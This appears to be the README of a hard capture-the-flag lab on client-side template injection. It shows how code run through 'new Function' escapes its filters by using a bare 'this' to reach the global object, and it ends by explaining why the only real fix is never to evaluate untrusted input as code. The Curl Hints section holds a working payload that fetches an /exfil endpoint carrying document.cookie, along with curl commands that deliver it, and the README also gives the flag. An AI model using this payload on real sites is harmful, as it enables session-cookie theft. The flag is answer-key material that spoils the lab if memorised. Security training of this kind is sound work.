# Client-Side Template Injection — Hard

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Hard — the filter is genuinely robust against "constructor"; the sandbox itself was never real

## Real-World Context

This is the deepest lesson in the whole category, and arguably the
real lesson of the historical AngularJS sandbox saga: you cannot patch
your way to a secure sandbox by filtering specific property names or
syntax patterns, one disclosed bypass at a time, because `new
Function()` (and `eval()`) were never actually sandboxed in the first
place — they execute genuine JavaScript with full access to everything
JavaScript can reach. Property-name filtering treats the symptom
(`.constructor` is how people usually reach `Function`) rather than the
disease (the evaluated code was never isolated from the page to begin
with).

## Objective

The filter is comprehensive now — it catches "constructor" spelled any
way, concatenated or not. Escape the "sandbox" without ever referencing
`constructor` at all.

Flag: `FLAG{client_side_template_injection_this_leak_hard_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11603
```

Visit: `http://localhost:11603`

## Tools to Use

- **Burp Suite** (Repeater) — confirm the medium-tier technique is
  genuinely dead now
- **curl** — set the payload and trigger/poll the review

## Hints

1. Confirm `'con'+'structor'` is rejected now, not just the literal
   word.
2. Forget about reaching `Function` through a property chain entirely.
   What does a bare `this` refer to, inside an ordinary (non-strict,
   non-arrow) function call, with no explicit receiver?
3. In non-strict JavaScript, that's the global object — `window`,
   here. You already have everything `window` has, directly.

## Curl Hints

```bash
PAYLOAD="{{this.fetch('/exfil?stolen='+this.document.cookie)}}"

curl -s -X POST http://localhost:11603/render --data-urlencode "message=$PAYLOAD"

curl -s http://localhost:11603/flag-for-review
sleep 2
curl -s http://localhost:11603/check-solve
```

## What's Actually Happening (read after solving)

```js
var fn = new Function('scope', 'with(scope){return (' + expr + ')}');
return String(fn(scopeObj));   // 🚨 fn() called with no explicit receiver
```

`fn(scopeObj)` calls the generated function without a `.call()`/`.apply()`
receiver — in non-strict mode (the default for `new Function()`-created
code), that means `this` inside it is the global object. No property
chain, no "constructor" anywhere, needed at all. This is precisely why
real AngularJS ultimately *removed* expression-sandboxing entirely in
version 1.6+ rather than continuing to patch bypasses — the team
concluded, correctly, that a secure sandbox built on top of `eval`-like
evaluation isn't achievable, and documented plainly that `{{}}`
expressions must never contain user-controlled, untrusted input,
full stop. That's the only durable fix for this entire lab: don't
evaluate untrusted strings as code — not "evaluate them more carefully."
